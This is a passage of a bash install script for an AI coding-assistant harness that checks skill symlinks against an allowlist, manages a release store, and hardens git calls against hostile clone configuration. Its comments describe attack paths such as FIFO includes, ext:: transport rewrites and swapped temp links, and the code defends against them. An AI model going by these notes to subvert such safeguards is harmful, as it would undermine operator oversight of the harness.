SKILLS_FINDINGS=0
skills_finding() {
  skills_resolve_severity
  SKILLS_FINDINGS=$((SKILLS_FINDINGS + 1))
  if [ "$SKILLS_SEVERITY" = fail ]; then
    bad "$1 [$SKILLS_RUNG_NOTE]"
    return 1
  fi
  warn "$1 [$SKILLS_RUNG_NOTE]"
  return 0
}

# skills_source_offered <name> — is home/skills/<name> OFFERED for projection
# (an external skill) rather than first-party? Pure. Prints why and returns 0
# when it is a symlink (whatever its target, a missing one included) or a real
# directory with a symlink anywhere inside it (`find` does not follow links, so
# it sees every one); a directory `find` cannot fully search counts as offered,
# the fail-closed reading — both a find error and a directory without u+rx,
# which BSD find skips with exit 0 when it is readable but not searchable.
# Returns 1 for a real directory with no symlink in it, and for a name with no
# such entry.
skills_source_offered() {
  local src="$SRC_DIR/$SKILLS_SRC_REL/$1" hit
  if [ -L "$src" ]; then
    printf 'is a symlink (→ %s)' "$(skills_show "$(readlink "$src")")"
    return 0
  fi
  [ -d "$src" ] || return 1
  if ! hit="$(find "$src" \( -type l -o \( -type d ! -perm -500 \) \) -print -quit 2>/dev/null)" \
     || [ "$hit" = "$src" ]; then
    printf 'could not be searched for symlinks inside it'
    return 0
  fi
  [ -n "$hit" ] || return 1
  if [ ! -L "$hit" ]; then
    printf 'holds a directory it cannot search, %s' "$(skills_show "${hit#"$src"/}")"
    return 0
  fi
  printf 'contains a symlink, %s (→ %s)' "$(skills_show "${hit#"$src"/}")" "$(skills_show "$(readlink "$hit")")"
  return 0
}

# skill_name_deniable <name> — is it a name the settings' deny rules can hold as it
# is? The one rule for which skills are projected (skills_source_admitted) and which
# are named in the deny rules (installed_entries), so none is only the first (SR-86).
skill_name_deniable() {
  local LC_ALL=C
  [[ "$1" =~ $SKILLS_NAME_ERE ]]
}

# skills_source_admitted <name> — may home/skills/<name> be projected? Not under a
# name no deny rule can hold (skill_name_deniable), at any rung. A real
# directory with no symlink in it is first-party: yes. An entry offered for
# projection (skills_source_offered): yes when allowlisted — with a note
# naming what it is and, for a symlink, where it resolves now, because the
# allowlist reviewed the name, not the link's target — otherwise reported, and
# refused at fail severity.
skills_source_admitted() {
  local name="$1" why src="$SRC_DIR/$SKILLS_SRC_REL/$1" to
  if ! skill_name_deniable "$name"; then
    bad "$SRC_DIR/$SKILLS_SRC_REL/$(skills_show "$name") has a name the settings' deny rules cannot hold (letters, digits, '.', '_' and '-', the first a letter or digit, at most 128) — it is not projected, since a session could replace its link; rename the skill"
    return 1
  fi
  why="$(skills_source_offered "$name")" || return 0
  if skills_is_allowed "$name"; then
    if [ -L "$src" ]; then
      if to="$(cd -P "$src" 2>/dev/null && pwd)"; then
        why="$why, resolving to $(skills_show "$to")"
      else
        why="$why, which resolves to no directory now"
      fi
    fi
    say "note: $SRC_DIR/$SKILLS_SRC_REL/$(skills_show "$name") $why — allowlisted, so it is projected; the allowlist reviewed the name, not where it resolves"
    return 0
  fi
  skills_finding "$SRC_DIR/$SKILLS_SRC_REL/$(skills_show "$name") $why: an external skill offered for projection that $SKILLS_ALLOWLIST_REL does not name — at the top rung it is not projected. Name it in the allowlist (a reviewed change) or replace the link with the skill's files"
}

# skills_source_dir_usable — is home/skills itself a real directory? A symlink
# there makes every skill projected from it external content, not this
# repository's reviewed files. So is a symlink ABOVE it (home -> elsewhere):
# its physical path is compared with the repository's. Reported once (not per
# skill); returns 1 at fail severity, where the caller projects nothing from it.
# A release without the directory fails at every rung (target_missing).
skills_source_dir_usable() {
  local src="$SRC_DIR/$SKILLS_SRC_REL" phys repo
  if [ -L "$src" ]; then
    skills_finding "$src is a symlink (→ $(skills_show "$(readlink "$src")")) — every skill projected from it would be external content, not this repository's reviewed files, and at the top rung nothing is projected from it. Replace the link with the directory"
    return
  fi
  # Missing: no skill would be projected, and the run would say it was done.
  [ -d "$src" ] || { target_missing "$CLAUDE_DIR/$SKILLS_LINK_REL" "$SKILLS_SRC_REL"; return 1; }
  phys="$(cd -P "$src" 2>/dev/null && pwd)" || phys=''
  repo="$(cd -P "$SRC_DIR" 2>/dev/null && pwd)" || repo=''
  [ -n "$phys" ] && [ -n "$repo" ] && [ "$phys" = "$repo/$SKILLS_SRC_REL" ] && return 0
  if [ -n "$phys" ]; then
    phys="resolves to $(skills_show "$phys") through a symlinked parent"
  else
    phys="could not be resolved to a physical path"
  fi
  skills_finding "$src $phys, not $(skills_show "$repo/$SKILLS_SRC_REL") — every skill projected from it would be external content, not this repository's reviewed files, and at the top rung nothing is projected from it. Replace the link with the directory"
}

# skills_dir_usable <dir> — may the runtime skills directory be written into?
# Judged BEFORE mkdir and before any link is made, like forge_dir_usable: with
# a SYMLINK there every link would be written through it into wherever it
# points, and every skill Claude Code loads would come from there. That is a
# finding at the rung's severity, returning 1 at fail severity, where apply
# projects nothing. A non-directory fails at every rung (`mkdir -p` over it
# would die with a raw errno).
skills_dir_usable() {
  local dir="$1"
  if [ -L "$dir" ]; then
    skills_finding "$dir is a symlink (→ $(skills_show "$(readlink "$dir")")) — the runtime skills directory must be a real directory; every skill Claude Code loads would come from wherever the link points, and at the top rung install writes nothing through it. Move it aside and re-run"
    return
  fi
  if [ -e "$dir" ] && [ ! -d "$dir" ]; then
    bad "$dir exists and is not a directory — move it aside and re-run."
    return 1
  fi
  return 0
}

# skills_reserved_exempt <dir> <entry> <name> — is <entry> exactly .trash or
# .staging, Claude Code's own folders, AS A REAL DIRECTORY with no SKILL.md of
# its own? Then print a note naming the exemption, so the output says what was
# not judged, count it in SKILLS_EXEMPTED, and return 0. A symlink by one of
# those names, or one holding a SKILL.md (a file or a link) that the loader
# would read, is not exempt.
SKILLS_EXEMPTED=0
skills_reserved_exempt() {
  # DEFERRED: AB#885 — exemption and source-walk readability are judged by
  # mode bits today; an ACL-hidden or unsearchable folder is handled there
  # (access(2) checks), operator-signed deferral 2026-11-02 (R3-S12/R3-S13).
  local dir="$1" entry="$2" name="$3"
  case "$name" in
    .trash|.staging) ;;
    *) return 1 ;;
  esac
  if [ -L "$entry" ] || [ ! -d "$entry" ]; then
    return 1
  fi
  if [ -e "$entry/SKILL.md" ] || [ -L "$entry/SKILL.md" ]; then
    return 1
  fi
  SKILLS_EXEMPTED=$((SKILLS_EXEMPTED + 1))
  say "note: $dir/$name is Claude Code's own $name folder, a real directory with no SKILL.md of its own; Claude Code does not load the skills nested in it, so it is exempt from the external-skills allowlist and its contents are not judged"
  return 0
}

# The names project_skills just linked — or, when it writes nothing (a
# rollout's preflight, a dry run), WOULD have linked: link_to replaces whatever
# symlink sits there. skills_link_pending <name> — is <name> one of them in a
# pass that wrote nothing? Then the runtime entry is judged as the projected
# link the apply pass leaves there, not as the link it replaces (one into a
# clone, from the layout before releases), so the preflight and the apply pass
# reach the same verdict. A pass that writes has replaced it already, and
# --check (which projects nothing) judges what is there.
SKILLS_LINKED=()
skills_link_pending() {
  local n
  [ "$MODE" != check ] && ! do_apply || return 1
  for n in ${SKILLS_LINKED[@]+"${SKILLS_LINKED[@]}"}; do
    [ "$n" = "$1" ] && return 0
  done
  return 1
}

# skills_report_unlisted <dir> — report every entry of the runtime skills
# directory that is not admitted. Admitted are: the projected link to a
# home/skills entry that is first-party or allowlisted; an allowlisted name as
# a real directory; Claude Code's reserved folders (skills_reserved_exempt).
# Enumerated with `find`, not a glob, so dot-named entries are seen too. A
# plain FILE is skipped: Claude Code loads a skill from a directory, so a stray
# file (.DS_Store) is not one; a symlink is judged whatever it points at now,
# because its target can change later. The directory itself is judged by
# skills_dir_usable. A directory find cannot list (a search-only mode, a read
# error) is a finding, not an empty one: find's failure arrives as an empty
# record, which no listed entry can be.
skills_report_unlisted() {
  local dir="$1" entry base
  [ -e "$dir" ] || return 0
  while IFS= read -r -d '' entry; do
    if [ -z "$entry" ]; then
      skills_finding "$dir could not be listed in full, so the external skills in it were not judged — Claude Code may still load them. Make it readable (chmod u+rx) and re-run" || true
      continue
    fi
    base="${entry##*/}"
    if [ -L "$entry" ] && { [ "$(readlink "$entry")" = "$LINK_ROOT/$SKILLS_SRC_REL/$base" ] \
                            || skills_link_pending "$base"; }; then
      # A projected link whose skill the release no longer has: install.sh made
      # it for an earlier release, so the apply pass removes it (R1).
      if [ ! -e "$SRC_DIR/$SKILLS_SRC_REL/$base" ] && [ ! -L "$SRC_DIR/$SKILLS_SRC_REL/$base" ]; then
        stale_link "$entry"
        continue
      fi
      # The projected link: first-party unless its source is offered for
      # projection and not allowlisted (a link made earlier, at a lower rung
      # or by hand, to a source that is a symlink or holds one, a dangling
      # one included).
      if ! skills_source_offered "$base" >/dev/null || skills_is_allowed "$base"; then
        continue
      fi
      skills_finding "$dir/$(skills_show "$base") links to $LINK_ROOT/$SKILLS_SRC_REL/$(skills_show "$base"), an external skill offered for projection that $SKILLS_ALLOWLIST_REL does not name — Claude Code loads it in every session. Remove the link, or name it in the allowlist (a reviewed change)" || true
      continue
    fi
    skills_reserved_exempt "$dir" "$entry" "$base" && continue
    if [ -f "$entry" ] && [ ! -L "$entry" ]; then
      continue
    fi
    if skills_is_allowed "$base"; then
      [ -L "$entry" ] || continue
      skills_finding "$dir/$(skills_show "$base") is allowlisted by name but is a symlink (→ $(skills_show "$(readlink "$entry")")) — an allowlisted external skill is admitted only as a real directory, because the name was reviewed, not wherever a link points. Replace the link with the skill's files" || true
      continue
    fi
    skills_finding "$dir/$(skills_show "$base") is an external skill that $SKILLS_ALLOWLIST_REL does not name — Claude Code loads it in every session. Remove it, or name it in the allowlist (a reviewed change)" || true
  done < <(find "$dir/" -mindepth 1 -maxdepth 1 -print0 2>/dev/null || printf '\0')
  return 0
}

# ── --print-projection (AB#698 / REQ-710) ────────────────────────────────────
# What the runtime is projected FROM, as data — the exact content of
# home/hooks/projection.list (a test asserts byte equality, so the two cannot
# drift; regenerate with `bash scripts/install.sh --print-projection >
# home/hooks/projection.list`). One entry per line:
#
#   <kind>|<repo path>|<link under ~/.claude>|<child glob>|<excluded children>
#
#   link     ~/.claude/<link> is a symlink to <repo path>         (projections)
#   each     every child of <repo path> matching <child glob> ('*/' = directories),
#            minus the excluded names, is linked as ~/.claude/<link>/<child>;
#            a file glob also means nothing ELSE matching it may sit there
#   content  not linked, but the runtime is derived from it (rendered settings,
#            the projection definition itself)
#
# The merge-to-main runtime-currency gate reads this list — from the default
# branch, as a git blob — and EXECUTES NOTHING (home/hooks/lib.sh
# hook_runtime_currency). It is derived here from the projection definitions
# above rather than restated, so a new projection cannot be added without the
# gate comparing it. Pure — touches nothing.
print_projection() {
  local link target
  printf '%s\n' '# home/hooks/projection.list — what the runtime is projected from (AB#698).'
  printf '%s\n' '# GENERATED by: bash scripts/install.sh --print-projection (do not edit by hand)'
  printf '%s\n' '# kind|repo path|link under ~/.claude|child glob|excluded children'
  while IFS='|' read -r link target; do
    [ -n "$target" ] || continue
    printf 'link|%s|%s||\n' "$target" "$link"
  done < <(projections)
  # The FIRST-PARTY skills projection: every real directory under the skills
  # source ("$SKILLS_SRC_REL"/*/), each linked by project_skills; the gate
  # skips a symlinked child ("a symlink is never projected"). project_skills
  # also gates on the AB#664 allowlist, which this map does not encode: a real
  # directory that holds a symlink is linked only when allowlisted (otherwise
  # the gate expects a link that is not there, and reports the runtime stale,
  # never current), and an allowlisted symlinked child is linked though the
  # gate does not look at it (install.sh --check judges it).
  printf 'each|%s|%s|*/|\n' "$SKILLS_SRC_REL" "$SKILLS_LINK_REL"
  printf 'each|%s|%s|%s|%s\n' "$FORGE_SRC_REL" "$FORGE_LINK_REL" "$FORGE_PORT_GLOB" "$FORGE_NOT_PROJECTED"
  printf 'content|%s|||\n' "$SETTINGS_BASE_REL"
  printf 'content|%s|||\n' "$INSTALL_SELF_REL"
}

# Runtime entries are exactly the git-ignored ones. Ask git rather than
# maintaining a hand-written list that drifts from .gitignore.
#
# `git ls-files --others` is asked, never `git status` (SR-42): it lists what
# the index does not hold and compares no tracked file, so no clean or process
# filter runs — not one the clone's config defines, whatever its name, nor one
# of the operator's own (git-lfs) that reads its settings from the clone — and
# there is no check of the config that the config could change after. What else
# the clone's config could make it run is off: fsmonitor and hooks by option, an
# on-demand fetch by GIT_NO_LAZY_FETCH. It does not look into a submodule.
#
# -z gives NUL-delimited, VERBATIM paths. Without it git quotes/escapes any path
# containing a tab, newline, quote or non-ASCII byte (and core.quotePath makes
# that worse), so the parsed path no longer names the file on disk and the entry
# is silently skipped — runtime state gets left behind in the repo.
#
# Fills the RUNTIME_ENTRIES array (command substitution would strip the NULs)
# with what `git status --ignored=matching --untracked-files=normal` names:
#   '!! <path>'  ignored: an ignored directory as a whole ('<path>/'), else
#                each ignored entry. git also lists every directory that holds
#                nothing but ignored entries; one that is followed by an entry
#                inside it is not ignored itself, and is dropped.
#   '?? <path>'  neither ignored nor tracked, a directory as a whole.
#
# It creates NO file, temp or other: it runs under --check-workspace too, which
# has no store and so no work directory. git's output is read through a process
# substitution; its stderr is kept in a variable; the exit status of each of the
# two calls follows its output as one last record, '/exit <status>:<stderr>',
# which no path can be taken for (git lists none that starts with '/').
#
# Returns non-zero, with RUNTIME_PROBE_ERR saying why and no entry, when git
# failed or a last record is missing. Callers MUST treat that as a failure,
# never as "nothing found".
RUNTIME_ENTRIES=()
RUNTIME_PROBE_ERR=''
collect_runtime_entries() {
  RUNTIME_ENTRIES=()
  RUNTIME_PROBE_ERR=''
  local LC_ALL=C rec held='' end='' mark='!!' rc
  while IFS= read -r -d '' rec; do
    [ -n "$rec" ] || continue
    case "$rec" in
      '/exit '*) ;;
      *) case "$held" in */) case "$rec" in "$held"*) held='' ;; esac ;; esac ;;
    esac
    [ -z "$held" ] || runtime_entry "$mark" "$held"
    held="$rec"
    case "$rec" in
      '/exit 0:'*) held='' end="$end+" mark='??' ;;
      '/exit '*) held='' end="$rec"; break ;;
    esac
  done < <(runtime_probe --ignored && runtime_probe --no-empty-directory)
  case "$end" in
    ++) return 0 ;;
    '/exit '*)
      rc="${end#/exit }" rc="${rc%%:*}"
      if [ "$rc" -eq 142 ]; then
        RUNTIME_PROBE_ERR="git ls-files was stopped: $(clone_stuck_why)"
      else
        RUNTIME_PROBE_ERR="git ls-files failed (exit $rc): $(show_text "${end#*:}")"
      fi
      ;;
    *) rc=1 RUNTIME_PROBE_ERR="git ls-files was cut off before it reported its exit status" ;;
  esac
  RUNTIME_ENTRIES=()
  return "$rc"
}

# runtime_probe <ls-files option> — one of collect_runtime_entries' two calls:
# its records, then its last one. The empty record before that ends a path git
# did not finish.
runtime_probe() {
  local rc=0 err=''
  { err="$({ GIT_OPTIONAL_LOCKS=0 GIT_NO_LAZY_FETCH=1 LC_ALL=C hooks_git -C "${CLONE_DIR:-$REPO_DIR}" \
      -c core.fsmonitor=false -c core.hooksPath=/dev/null \
      ls-files -z --others --exclude-standard --directory "$1" >&3; } 2>&1)" || rc=$?; } 3>&1
  printf '\0/exit %s:%s\0' "$rc" "$err"
  return "$rc"
}

# runtime_entry <mark> <path> — add one entry, but for the repo root's own
# .claude/. That is project-scope config (settings.local.json etc.), not runtime
# state: it belongs to the checkout, not the user's ~/.claude. It is git-ignored
# (see .gitignore) purely so a still-symlinked legacy checkout can never commit
# it, which otherwise makes it indistinguishable from genuine runtime leakage
# here. Exclude the root entry and anything under it; a nested foo/.claude is
# out of scope.
#
# The 'anything under it' half is load-bearing since Phase 3: .gitignore now
# says '.claude/*' with a '!.claude/gate.json' exception (the protected-path
# declaration has to be tracked), and git reports the ignored CHILDREN
# individually rather than collapsing them into one '.claude/' entry. Matching
# only the exact root would make every project-local .claude file — and the
# per-worktree wi-context.json marker — read as runtime leakage.
runtime_entry() {
  case "${2%/}" in
    .claude|.claude/*) return 0 ;;
  esac
  RUNTIME_ENTRIES+=("$1 $2")
}

# ── Release store (AB#1037 / REQ-1029, REQ-1045) ─────────────────────────────
# The harness in effect is a RELEASE, never a workspace. Releases live side by
# side in a store this script owns, outside ~/.claude and outside every git
# checkout that does not ignore it (store_resolve):
#
#   <store>/releases/<tag>/                the tag's tree as origin holds it,
#                                          fetched into a fresh repository and
#                                          exported without .git; its files and
#                                          directories are read-only (a-w)
#   <store>/releases/<tag>/.release.json   manifest: tag, commit, tree, the
#                                          origin it was verified against; per
#                                          file its path, git blob id and
#                                          sha256; per symlink its target
#   <store>/origin                         the pinned origin: one URL, mode 0444,
#                                          written by --set-origin alone. Every
#                                          release is asked from it
#   <store>/current  -> releases/<tag>     the release in effect
#   <store>/previous -> releases/<tag>     what --rollback puts back
#   <store>/.lock/                         held by the one run changing the store
#   <store>/.switch                        journal of a switch in progress
#   <store>/.unsealed                      the one release a run has open for
#                                          writing (release_open)
#
# Every link in ~/.claude points THROUGH <store>/current, so what is in effect
# changes with one rename(2) of `current`, and nothing in a clone — its branch,
# its uncommitted edits, its removal — is ever part of what sessions run. There
# is deliberately no mode, flag, environment variable or setting that makes a
# workspace the source: each way of asking for one is refused with the reason
# (REQ-1045).
STORE_ENV='CLAUDE_HARNESS_STORE'
STORE=''
STORE_PHYS=''
RELEASE_MANIFEST='.release.json'
RELEASE_SCHEMA='harness-release/v1'
SWITCH_JOURNAL='.switch'
UNSEALED_MARK='.unsealed'
ORIGIN_PIN='origin'
# The longest origin URL that is pinned, and the most of a name read from a
# clone's config that is worked on: bash cuts longer text in quadratic time.
ORIGIN_MAX=4096
# Names someone might reach for to make a workspace the source. None is
# honoured; setting one is refused instead of silently ignored.
SOURCE_OVERRIDE_VARS='HARNESS_SOURCE CLAUDE_HARNESS_SOURCE'
# A settings key naming a harness source (any case, `_` optional, with or
# without a CLAUDE_ prefix), at any depth of a settings file.
SOURCE_SETTING_RE='^(claude_?)?harness_?source$'
# The rollout's staging directory, removed on every exit path until it has been
# renamed into releases/; the run's private work directory (RUN_WORK: the fresh
# repository origin is fetched into, temp files).
STAGE=''
RUN_WORK=''
ORIGIN_GITDIR=''
# The release this run has open for writing (release_open).
UNSEALED=''
release_cleanup() {
  [ -z "$UNSEALED" ] || release_close "$UNSEALED" 2>/dev/null || true
  [ -z "$STAGE" ] || remove_tree "$STAGE"
  [ -z "$RUN_WORK" ] || remove_tree "$RUN_WORK"
  [ -z "$SETTINGS_STAGED" ] || rm -f "$SETTINGS_STAGED"
  STAGE='' RUN_WORK='' ORIGIN_GITDIR='' SETTINGS_STAGED='' UNSEALED=''
}

# remove_tree <path> — remove a tree install.sh made, read-only directories
# (a sealed release, SR-20) included. A link is removed, never followed.
remove_tree() {
  if [ -L "$1" ]; then rm -f "$1"; return; fi
  [ -e "$1" ] || return 0
  chmod -R u+w "$1" 2>/dev/null || true
  rm -rf "$1"
}

# run_work — create the run's private work directory once (mode 700) and print
# nothing; 1 when it cannot be made, RUN_WORK_WHY saying why. It is always IN
# the release store, outside every agent's write reach like the releases — for
# --check and every dry run too, which hold no lock (SR-23). EVERY temp file of
# a run that reads or writes the store lies in it: the fresh repository origin
# is fetched into, whose config git reads; the files a verdict is computed from;
# the preflight's log and the allowlist snapshot, each made by explicit path;
# and, through TMPDIR, exported here as its tmp/, whatever a child process
# makes. In $TMPDIR as the run found it, or anywhere else an agent can write,
# any of these could be swapped for a link the next write follows (SR-28, SR-29,
# R38). TMPDIR does not cover a here-document or here-string: bash 3.2 writes
# one to /var/tmp or /tmp whatever it says. So this script holds none (SR-43),
# and does not run the release's resolver under such a bash
# (skills_resolve_severity). main calls run_work (work_begin) before any mode
# driver runs, and where it fails the run is refused: there is no fallback. One
# run goes without: a rollout's dry run before any store exists, which reads no
# store and makes no file at all (STORE_ABSENT). What a run writes
# outside it is what it is for: the store, ~/.claude (settings.json is staged
# beside itself, for the rename), the MCP registration, the clone's git config.
#
# The store must exist and pass the store's own checks (store_path_problem). The
# directory goes when the run ends (release_cleanup); one a killed run left is
# removed by the next locked run's store_sweep, which reads the pid in owner to
# tell it from a live run's.
RUN_WORK_WHY=''
run_work() {
  [ -z "$RUN_WORK" ] || return 0
  local why
  RUN_WORK_WHY=''
  if [ -z "$STORE" ] || { [ ! -e "$STORE" ] && [ ! -L "$STORE" ]; }; then
    RUN_WORK_WHY="the release store ${STORE:-(none)} does not exist, so no release is in effect on this machine and this run has nowhere to work: install.sh makes its temp files only inside the store, never in \$TMPDIR, which agents can write. Only --set-origin creates the store; --check, --rollback, a plain run and their dry runs need it — pin the origin of the releases, then roll one out: $SELF_CMD --set-origin <url>, then $SELF_CMD --release <tag>"
    return 1
  fi
  if ! why="$(store_path_problem "$STORE")"; then
    RUN_WORK_WHY="$why, so no work directory is made in the release store"
    return 1
  fi
  RUN_WORK="$(mktemp -d "$STORE/.install-work.XXXXXX")" || {
    RUN_WORK='' RUN_WORK_WHY="mktemp could not create a work directory in the release store $STORE — install.sh works nowhere else, and an agent session's sandbox refuses every write into the store: run it outside one"
    return 1
  }
  if ! chmod 700 "$RUN_WORK" || ! printf '%s\n' "$$" >"$RUN_WORK/owner" \
     || ! mkdir -m 700 "$RUN_WORK/tmp"; then
    RUN_WORK_WHY="the work directory $RUN_WORK in the release store could not be set up"
    remove_tree "$RUN_WORK"
    RUN_WORK=''
    return 1
  fi
  # The claude CLI (register_mcp) has a temp directory variable of its own. The
  # words are quoted whole because shellcheck reads validate-config.sh together
  # with this file, which it sources in a subshell, and would report every TMPDIR
  # there as changed by it (SC2031).
  export "TMPDIR=$RUN_WORK/tmp" "CLAUDE_CODE_TMPDIR=$RUN_WORK/tmp"
}

# work_begin — run_work, its failure recorded: the run is refused.
work_begin() {
  run_work && return 0
  bad "$RUN_WORK_WHY"
  return 1
}

# Every git call that judges or reads a release — the clone's refs, the fresh
# repository's objects — runs under this environment and these options (SR-2,
# SR-4, SR-17, SR-18): nothing from the environment selects the repository, its
# objects, its refs or its configuration; no system or global config is read;
# replace refs and commit-graphs are ignored; a missing object is never fetched
# on demand (a promisor remote's lazy fetch would run the clone's transport
# configuration); no hook, fsmonitor, pager or prompt runs.
REL_GIT_ENV=(env -u GIT_DIR -u GIT_WORK_TREE -u GIT_INDEX_FILE -u GIT_COMMON_DIR
  -u GIT_OBJECT_DIRECTORY -u GIT_ALTERNATE_OBJECT_DIRECTORIES
  -u GIT_CONFIG -u GIT_CONFIG_PARAMETERS -u GIT_CONFIG_COUNT -u GIT_CONFIG_SYSTEM
  -u GIT_REPLACE_REF_BASE -u GIT_NAMESPACE -u GIT_GRAFT_FILE -u GIT_SHALLOW_FILE
  -u GIT_ATTR_SOURCE -u GIT_EXTERNAL_DIFF
  GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null GIT_NO_REPLACE_OBJECTS=1
  GIT_NO_LAZY_FETCH=1 GIT_TERMINAL_PROMPT=0 GIT_PAGER=cat GIT_OPTIONAL_LOCKS=0)
REL_GIT_OPTS=(--no-replace-objects --no-pager -c core.hooksPath=/dev/null -c core.fsmonitor=false
  -c core.commitGraph=false)

# git on the clone this script runs from — read-only use only: its tag of a
# release's name, and its origin URL, which is compared with the pinned one and
# decides nothing. No release content is read from it.
rel_git() {
  clone_limited "${REL_GIT_ENV[@]}" git "${REL_GIT_OPTS[@]}" -C "$REPO_DIR" "$@"
}

# clone_limited <command...> — a git call on a clone, ended by SIGALRM (status
# 142) after CLONE_WAIT seconds, with nothing on its stdin. Every agent session
# can write the clone's config, and git opens what that names: an include or
# core.excludesFile that is a FIFO blocks it for ever (SR-57, R72), and an
# include of /dev/stdin would wait on the Operator's terminal (SR-62). So EVERY
# git call that reads a clone goes through here, by rel_git, hooks_git or
# store_resolve; one check before them would leave the time after it. perl's
# alarm outlives the exec. 127 without perl: nothing is read without the limit.
CLONE_WAIT=10
clone_limited() {
  command -v perl >/dev/null 2>&1 || { echo "perl, which limits how long git may take on a clone, is not on PATH" >&2; return 127; }
  perl -e '$SIG{ALRM} = "DEFAULT"; alarm shift; exec { $ARGV[0] } @ARGV or exit 126' "$CLONE_WAIT" "$@" </dev/null
}

# clone_git_answers — does git get through this clone's config at all? Asked
# before the steps that ask git about the clone, so that a config that never
# answers is named once, not waited for in each of their calls. Those have the
# limit too: the config can change after this. Only "no answer in time" is 1,
# and it is remembered: any other failure, and a missing perl, are for those
# steps to report.
CLONE_STUCK=0
clone_git_answers() {
  local rc=0
  [ "$CLONE_STUCK" -eq 0 ] || return 1
  { hooks_git -C "$REPO_DIR" config --get core.hooksPath >/dev/null || rc=$?; } 2>/dev/null
  [ "$rc" -ne 142 ] || CLONE_STUCK=1
  [ "$CLONE_STUCK" -eq 0 ]
}
clone_stuck_why() {  # [checkout]
  printf "git did not get through this clone's config (%s), or a file it names, in %s seconds — one of them may never answer; look at the include.path, core.excludesFile and core.attributesFile entries there, and for an ignore file that is no regular file — or the clone is too large or too slow to answer in that time" \
    "$(show_text "${1:-${CLONE_DIR:-$REPO_DIR}}/.git")" "$CLONE_WAIT"
}

# git on the FRESH repository a release is fetched into (fresh_repo), with no
# configuration at all: every object in it arrived through git's own transfer,
# which computes each object's id from its content, so a tree or commit read
# here is the one origin holds (SR-16), and ancestry is walked from those
# commits, never from a commit-graph (SR-17).
fresh_git() {
  "${REL_GIT_ENV[@]}" GIT_DIR="$ORIGIN_GITDIR" git "${REL_GIT_OPTS[@]}" "$@"
}

# The environment for talking to ORIGIN (R20, SR-4, CR-5, SR-18). The fresh
# repository holds no configuration, so nothing the CLONE's config says applies
# — no remote.*.uploadpack, core.sshCommand, url.*.insteadOf, credential helper,
# proxy or promisor — but the operator's own system and global config are read,
# as they are by every git command the operator runs: that is where a credential
# helper, an insteadOf rewrite or a proxy for a private origin lives. WHICH files
# those are is the environment's to say (HOME, XDG_CONFIG_HOME, GIT_CONFIG_GLOBAL,
# GIT_CONFIG_SYSTEM), and that environment is the caller's: the Operator's in a
# run the Operator starts, an agent session's in a --check that session starts,
# which can so redirect the pinned URL. PATH does the same for git itself, so
# dropping single variables would settle nothing: a run's answer is worth no more
# than the environment it was started in (SR-59, docs/security.md). What is
# dropped here keeps out what is left behind unseen: the environment cannot select
# a repository or inject configuration (GIT_CONFIG_PARAMETERS, GIT_CONFIG_COUNT),
# nor allow a transport origin_net turns off: git reads GIT_ALLOW_PROTOCOL before
# protocol.*.allow. GIT_SSH*, GIT_PROXY_COMMAND and GIT_ASKPASS are inherited on
# purpose, as that config is.
ORIGIN_NET_ENV=(env -u GIT_DIR -u GIT_WORK_TREE -u GIT_INDEX_FILE -u GIT_COMMON_DIR
  -u GIT_OBJECT_DIRECTORY -u GIT_ALTERNATE_OBJECT_DIRECTORIES
  -u GIT_CONFIG -u GIT_CONFIG_PARAMETERS -u GIT_CONFIG_COUNT
  -u GIT_REPLACE_REF_BASE -u GIT_NAMESPACE -u GIT_GRAFT_FILE -u GIT_SHALLOW_FILE
  -u GIT_ATTR_SOURCE -u GIT_EXTERNAL_DIFF -u GIT_ALLOW_PROTOCOL
  GIT_NO_REPLACE_OBJECTS=1 GIT_NO_LAZY_FETCH=1 GIT_PAGER=cat)

# fresh_repo — make the run's fresh, bare repository (no template, no hooks, no
# config beyond git init's own) once; 1 when it cannot be made.
fresh_repo() {
  [ -z "$ORIGIN_GITDIR" ] || return 0
  run_work || return 1
  "${REL_GIT_ENV[@]}" git init -q --bare --template= "$RUN_WORK/origin.git" >/dev/null 2>&1 || return 1
  ORIGIN_GITDIR="$RUN_WORK/origin.git"
}

# origin_net <git args...> — git ls-remote / fetch against origin, in the fresh
# repository, its stderr kept in $RUN_WORK/origin.err for origin_err. The ext::
# and fd:: transports are off whatever any config or the environment says (an
# insteadOf rewrite into ext:: included); the working directory is /, so nothing
# is resolved from the clone or from where the run was started.
origin_net() {
  ( cd / && "${ORIGIN_NET_ENV[@]}" GIT_DIR="$ORIGIN_GITDIR" \
      git --no-replace-objects --no-pager -c core.hooksPath=/dev/null -c core.fsmonitor=false \
        -c core.commitGraph=false -c fetch.writeCommitGraph=false -c gc.auto=0 \
        -c maintenance.auto=false -c protocol.ext.allow=never -c protocol.fd.allow=never \
        "$@" ) 2>"$RUN_WORK/origin.err"
}

# origin_err — git's own words from origin_net, as they may be printed: its
# first lines (git names the cause first and generic advice after), one line of
# printable ASCII (show_text, last: what is masked is matched byte for byte), all
# user-info masked: the user-info of <url>, the origin asked, wherever it is
# quoted (its spelling may hold a space or a quote), and then every word up to
# its last '@' (a URL git or ssh rewrote, or shortened to user@host), or up to a
# %40 that comes before any path (SR-64).
# LC_ALL=C and -a: GNU grep prints no line that holds a byte the locale cannot
# decode, only that a "binary file matches" (CI-1). `|| true`: head stops after
# three lines, which ends grep by SIGPIPE when git wrote much more, and what was
# read by then is what is shown (SR-49).
origin_err() {  # <url>
  local e='' ui masked out=''
  if [ -f "$RUN_WORK/origin.err" ]; then
    e="$(LC_ALL=C grep -av '^[[:space:]]*$' "$RUN_WORK/origin.err" 2>/dev/null | head -n 3 | LC_ALL=C tr '\n' ' ' | LC_ALL=C tr -d '[:cntrl:]')" || true
  fi
  masked="$(origin_mask "$1")"
  if [ "$masked" != "$1" ]; then
    ui="${1%"${masked##*\*\*\*@}"}"
    [[ ! "$ui" =~ $ORIGIN_SCHEME_RE ]] || ui="${ui#"${BASH_REMATCH[0]}"}"
    while [ "$ui" != @ ]; do
      case "$e" in
        *"$ui"*) out="$out${e%%"$ui"*}***@" e="${e#*"$ui"}" ;;
        *) break ;;
      esac
    done
    e="$out$e"
  fi
  e="$(printf '%s' "$e" | LC_ALL=C sed -E "s|([A-Za-z][A-Za-z0-9+.-]*://)?[^[:space:]'\"]*@|\\1***@|g; s#(^|://|[[:space:]'\"])[^[:space:]'\"/]*%40#\\1***@#g")"
  show_text "${e:-git printed nothing}"
}

# origin_show <url> — the URL as it may be printed, a refused one included:
# origin_mask's, as printable ASCII (SR-47: a clone names it, and a C1 control or
# a bidi override would steer or disguise the line the Operator judges the origin
# by). No other function but origin_show_whole prints an origin URL; what is
